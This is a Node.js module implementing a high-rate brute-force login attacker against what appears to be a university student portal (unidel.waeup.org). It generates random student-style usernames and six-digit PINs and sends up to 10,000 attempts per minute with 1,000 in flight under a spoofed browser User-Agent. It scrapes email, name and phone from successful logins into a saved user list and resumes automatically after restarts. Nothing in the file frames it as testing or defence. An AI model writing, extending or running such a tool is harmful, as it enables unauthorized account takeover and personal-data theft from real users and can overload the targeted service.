const axios = require('axios');
const fs = require('fs');
const path = require('path');
const Database = require('./database');

const DATA_DIR = path.join(__dirname, '..', 'data');
const LOGS_DIR = path.join(__dirname, '..', 'logs');
const STATE_FILE = path.join(DATA_DIR, 'engine_state.json');

function envInt(name, fallback) {
    const v = parseInt(process.env[name], 10);
    return Number.isFinite(v) && v > 0 ? v : fallback;
}

class CredentialEngine {
    constructor() {
        this.LOGIN_URL = process.env.LOGIN_URL || 'https://unidel.waeup.org/login';
        this._isRunning = false;
        this.timerId = null;
        this.inFlight = 0;
        this.attemptAccumulator = 0;

        // Throughput settings: 10,000 attempts per minute with up to 1,000 in flight.
        this.targetPerMinute = envInt('TARGET_PER_MINUTE', 10000);
        this.maxConcurrency = envInt('MAX_CONCURRENCY', 1000);
        this.tickMs = 100;
        this.maxLogsInMemory = 1000;

        // Ensure directories exist before loading persisted files.
        [DATA_DIR, LOGS_DIR].forEach(dir => {
            if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
        });

        this.usersFile = path.join(DATA_DIR, 'users.json');
        this.logsDir = LOGS_DIR;
        this.logsFile = this.getLogFile(new Date());
        this.db = new Database();

        // Load persisted state so the session survives restarts.
        const persisted = this.loadState();
        this.stats = {
            total_generated: 0,
            successful_logins: 0,
            failed_logins: 0,
            started_at: null,
            ...(persisted.stats || {})
        };

        this.users = this.loadUsers();
        this.logs = this.loadLogs();

        // Async append stream for attempts.
        this.logStream = fs.createWriteStream(this.logsFile, { flags: 'a' });
        this.logStream.on('error', (e) => console.error('Log stream error:', e.message));

        // Create axios instance with config
        this.axiosClient = axios.create({
            timeout: envInt('REQUEST_TIMEOUT_MS', 30000),
            maxRedirects: 5,
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
        });

        // Periodically persist stats so a crash loses at most ~1 second.
        this.stateFlushId = setInterval(() => this.saveState(), 1000);
        if (this.stateFlushId.unref) this.stateFlushId.unref();

        // Resume automatically if the engine was running before the restart.
        if (persisted.running) {
            console.log('↻ Engine was running before restart. Resuming automatically.');
            this.start();
        }
    }

    getLogFile(date) {
        return path.join(LOGS_DIR, `attempts_${date.toISOString().split('T')[0]}.log`);
    }

    findLatestLogFile() {
        try {
            const files = fs.readdirSync(LOGS_DIR)
                .filter(f => /^attempts_.*\.log$/.test(f))
                .sort();
            if (files.length === 0) return null;
            return path.join(LOGS_DIR, files[files.length - 1]);
        } catch (e) {
            return null;
        }
    }

    loadState() {
        try {
            if (fs.existsSync(STATE_FILE)) {
                return JSON.parse(fs.readFileSync(STATE_FILE, 'utf8')) || {};
            }
        } catch (e) {
            console.error('Error loading engine state:', e.message);
        }
        return {};
    }

    saveState() {
        const payload = {
            running: this._isRunning,
            stats: this.stats,
            target_per_minute: this.targetPerMinute,
            max_concurrency: this.maxConcurrency,
            saved_at: new Date().toISOString()
        };
        try {
            fs.writeFileSync(STATE_FILE, JSON.stringify(payload, null, 2));
        } catch (e) {
            console.error('Error saving engine state:', e.message);
        }
    }

    generateUsername() {
        return 'D102' + Math.floor(1000 + Math.random() * 9000);
    }

    generatePassword() {
        return String(Math.floor(100000 + Math.random() * 900000));
    }

    generateCredential() {
        return {
            username: this.generateUsername(),
            password: this.generatePassword()
        };
    }

    loadUsers() {
        try {
            if (fs.existsSync(this.usersFile)) {
                const data = fs.readFileSync(this.usersFile, 'utf8');
                const parsed = JSON.parse(data);
                return Array.isArray(parsed) ? parsed : [];
            }
        } catch (e) {
            console.error('Error loading users:', e.message);
        }
        return [];
    }

    saveUsers() {
        try {
            fs.writeFileSync(this.usersFile, JSON.stringify(this.users, null, 2));
        } catch (e) {
            console.error('Error saving users:', e.message);
        }
    }

    loadLogs() {
        try {
            const latest = this.findLatestLogFile();
            if (!latest) return [];
            const lines = fs.readFileSync(latest, 'utf8').split('\n').filter(Boolean);
            const recent = lines.slice(-this.maxLogsInMemory);
            const logs = [];
            for (const line of recent) {
                try {
                    logs.push(JSON.parse(line));
                } catch (e) {
                    // Skip malformed line.
                }
            }
            return logs;
        } catch (e) {
            console.error('Error loading logs:', e.message);
            return [];
        }
    }

    logAttempt(credential, success, userInfo = null, error = null) {
        const logEntry = {
            timestamp: new Date().toISOString(),
            username: credential.username,
            password: credential.password,
            success,
            user_info: userInfo,
            error
        };

        this.logs.push(logEntry);
        if (this.logs.length > this.maxLogsInMemory) {
            this.logs.splice(0, this.logs.length - this.maxLogsInMemory);
        }

        try {
            this.logStream.write(JSON.stringify(logEntry) + '\n');
        } catch (e) {
            console.error('Error writing log:', e.message);
        }
    }

    async attemptLogin(username, password) {
        const url = `${this.LOGIN_URL}?login=${username}&password=${password}`;

        try {
            const response = await this.axiosClient.get(url);

            // Try to extract user information
            const userInfo = this.extractUserInfo(response.data, username);
            return userInfo;
        } catch (error) {
            throw new Error(`Login request failed: ${error.message}`);
        }
    }

    extractUserInfo(html, username) {
        if (typeof html !== 'string') return null;
        const emailMatch = html.match(/["']?email["']?\s*:\s*["']([^"']+)["']/i);
        const nameMatch = html.match(/["']?name["']?\s*:\s*["']([^"']+)["']/i);
        const phoneMatch = html.match(/["']?phone["']?\s*:\s*["']([^"']+)["']/i);

        const userInfo = {
            username,
            email: emailMatch ? emailMatch[1] : `${username}@example.com`,
            full_name: nameMatch ? nameMatch[1] : `User ${username}`,
            phone_number: phoneMatch ? phoneMatch[1] : '',
            logged_in_at: new Date().toISOString()
        };

        return (emailMatch || nameMatch || phoneMatch) ? userInfo : null;
    }

    async processCredential(credential) {
        this.stats.total_generated++;

        const result = {
            credential,
            success: false,
            timestamp: new Date().toISOString()
        };

        try {
            const userInfo = await this.attemptLogin(credential.username, credential.password);

            if (userInfo) {
                this.stats.successful_logins++;
                this.users.push(userInfo);
                this.saveUsers();
                result.success = true;
                result.user_info = userInfo;
                this.logAttempt(credential, true, userInfo);
            } else {
                this.stats.failed_logins++;
                this.db.addFailed(credential.username, credential.password, 'Login failed');
                result.error = 'Login failed';
                this.logAttempt(credential, false, null, 'Login failed');
            }
        } catch (error) {
            this.stats.failed_logins++;
            this.db.addFailed(credential.username, credential.password, error.message);
            result.error = error.message;
            this.logAttempt(credential, false, null, error.message);
        }

        return result;
    }

    async runOnce() {
        // Try a bounded number of times to find a username not already failed.
        for (let i = 0; i < 50; i++) {
            const credential = this.generateCredential();
            if (this.db.isFailed(credential.username)) continue;
            return this.processCredential(credential);
        }
        return null;
    }

    scheduleTick() {
        if (!this._isRunning) return;

        const perSecond = this.targetPerMinute / 60;
        const perTick = perSecond * (this.tickMs / 1000);
        this.attemptAccumulator += perTick;

        let toDispatch = Math.floor(this.attemptAccumulator);
        this.attemptAccumulator -= toDispatch;

        while (toDispatch > 0 && this.inFlight < this.maxConcurrency && this._isRunning) {
            toDispatch--;
            this.inFlight++;

            this.runOnce()
                .then((result) => {
                    if (!result) return;
                    const status = result.success ? '✓ SUCCESS' : '✗ FAILED';
                    const timestamp = result.timestamp.split('T')[1].split('.')[0];
                    if (result.success) {
                        console.log(`[${timestamp}] ${status} - ${result.credential.username} -> ${result.user_info?.email || 'N/A'}`);
                    }
                })
                .catch(() => {
                    // Attempt failed; stats/DB already handled in processCredential.
                })
                .finally(() => {
                    this.inFlight--;
                });
        }
    }

    start() {
        if (this._isRunning) return;

        this._isRunning = true;
        if (!this.stats.started_at) {
            this.stats.started_at = new Date().toISOString();
        }

        console.log(`🚀 Engine started at ${new Date().toISOString()}`);
        console.log(`🎯 Login URL: ${this.LOGIN_URL}`);
        console.log(`⚡ Target: ${this.targetPerMinute} attempts/min, max concurrency: ${this.maxConcurrency}`);

        this.saveState();
        this.timerId = setInterval(() => this.scheduleTick(), this.tickMs);
        this.scheduleTick();
    }

    stop() {
        if (!this._isRunning) return;

        this._isRunning = false;
        if (this.timerId) {
            clearInterval(this.timerId);
            this.timerId = null;
        }

        this.saveState();
        console.log(`\n🛑 Engine stopped at ${new Date().toISOString()}`);
        this.printStats();
    }

    isRunning() {
        return this._isRunning;
    }

    getStats() {
        return { ...this.stats };
    }

    getUsers() {
        return [...this.users];
    }

    getLogs() {
        return [...this.logs];
    }

    printStats() {
        const dbStats = this.db.getStats();
        console.log('\n' + '='.repeat(50));
        console.log('CREDENTIAL ENGINE STATISTICS');
        console.log('='.repeat(50));
        console.log(`Total Generated:    ${this.stats.total_generated}`);
        console.log(`Successful Logins:  ${this.stats.successful_logins}`);
        console.log(`Failed Logins:      ${this.stats.failed_logins}`);
        console.log(`Total in DB:        ${dbStats.total_failed}`);
        console.log(`Users Saved:        ${this.users.length}`);
        console.log('='.repeat(50));
    }

    cleanup() {
        if (this._isRunning) this.stop();
        clearInterval(this.stateFlushId);
        this.saveState();
        this.db.close();
        if (this.logStream) this.logStream.end();
    }
}

module.exports = CredentialEngine;